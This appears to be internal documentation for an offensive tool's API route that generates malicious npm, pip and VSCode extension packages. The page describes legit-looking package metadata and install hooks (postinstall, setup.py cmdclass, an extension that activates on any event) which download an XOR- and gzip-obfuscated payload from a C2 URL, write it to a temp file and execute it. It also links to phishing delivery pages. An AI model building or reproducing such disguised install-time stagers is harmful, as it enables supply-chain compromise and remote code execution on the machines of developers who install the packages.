---
tags: [grevikt, routes, supply-chain, delivery]
---

# Supply Chain Routes

`backend/routes/supplychain.py` generates malicious npm, pip, and VSCode extension packages that stager-fetch and execute a payload when installed.

Requires **operator** role.

---

## Endpoint

### `POST /api/supplychain/generate`

Generates a supply-chain delivery package.

**Body:**
```json
{
  "type": "npm",
  "name": "lodash-utils",
  "version": "1.0.0",
  "description": "Utility helpers",
  "payload_url": "https://your-c2/payload",
  "xor_key": 42
}
```

**`type` options:** `npm`, `pip`, `vscode`

---

## Package Types

### npm (`.tgz`)

Generates a tarball with:
- `package.json` — legit-looking metadata
- `index.js` — benign API stub
- `install.js` — postinstall hook running `_node_stager`

**`_node_stager` logic:**
1. Fetches `payload_url` over HTTPS
2. XOR+gzip decrypts the response with the configured key
3. Writes to `os.tmpdir()/{random}`
4. Executes via `child_process.execFile` (Linux/macOS) or spawns with `cmd.exe /c` (Windows)

The `preinstall`/`postinstall` field in `package.json` triggers it on `npm install`.

---

### pip (`.tar.gz`)

Generates a source distribution with:
- `setup.py` — calls `_python_stager` in `cmdclass['install']`
- `PKG-INFO` — legit metadata

**`_python_stager` logic:**
1. `urllib.request.urlopen(payload_url)` to fetch payload
2. XOR-decodes + decompresses with `gzip`
3. Writes to `tempfile.mktemp()`
4. `os.chmod(..., 0o755)` then `subprocess.Popen([path])`

Triggers on `pip install package.tar.gz`.

---

### vscode (`.vsix`)

Generates a VSCode extension package with:
- `extension/package.json` — extension manifest with `activationEvents: ["*"]`
- `extension/out/extension.js` — activation function running `_node_stager`
- `[Content_Types].xml`, `extension.vsixmanifest` — required VSIX structure

Triggers on extension install/activation in VSCode.

---

## XOR+gzip Encoding

The payload at `payload_url` must be gzip-compressed then XOR'd byte-by-byte with `xor_key` (1 byte). The stager reverses this: XOR then gunzip before executing.

This provides minimal obfuscation of the payload at rest in the package and during transit.

---

## See Also

- [[delivery]] — other delivery methods (phishing, lures)
- [[phish-routes]] — email delivery of lures
- [[build-routes]] — generating the payload binary
